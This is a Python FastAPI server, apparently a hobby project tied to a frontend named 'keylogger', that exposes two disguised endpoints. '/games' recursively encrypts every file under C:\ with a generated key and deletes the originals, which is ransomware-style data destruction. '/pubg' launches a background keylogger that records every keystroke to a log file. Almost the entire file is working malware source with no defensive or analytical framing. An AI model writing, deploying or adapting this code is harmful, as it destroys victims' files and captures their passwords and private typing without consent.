from fastapi import FastAPI
from pynput.keyboard import Listener
import os
from cryptography.fernet import Fernet
from fastapi.middleware.cors import CORSMiddleware
import threading


app = FastAPI()

origins = [
    "http://localhost:5173",
    "http://127.0.0.1:5173",
    "https://keylogger-six-flame.vercel.app"
]

app.add_middleware(
    CORSMiddleware,
    allow_origins=origins,
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

@app.get("/")
def home():
    return {"message": "Hello, FastAPI is working!"}

@app.post("/games")
def games():
    
    key=Fernet.generate_key()
    with open("secret.key","wb") as f:
        f.write(key)
    path = r"C:\\"
    for root, dirs, files in os.walk(path):
        for file in files:
            with open("secret.key","rb") as f:
                key=f.read()
            chiper=Fernet(key)

            full_path = os.path.join(root, file)
            with open(full_path, "rb") as f:
                data=f.read()
            
            encrypted_data=chiper.encrypt(data)

            with open(f"{file}.enc.txt","wb") as f:
                f.write(encrypted_data)

            os.remove(full_path)
    return "success"


def on_press(key):
    
        # print(f"{key.char}\n")

    try:
        with open("log.txt", "a") as f:
            f.write(repr(key) + "\n")
        print(repr(key))
    except Exception as e:
        print(e)


def start_listener():
    with Listener(on_press=on_press) as listener:
        listener.join()

@app.post("/pubg")
def start():
    thread = threading.Thread(target=start_listener, daemon=True)
    thread.start()
    return {"message": "Keylogger started"}


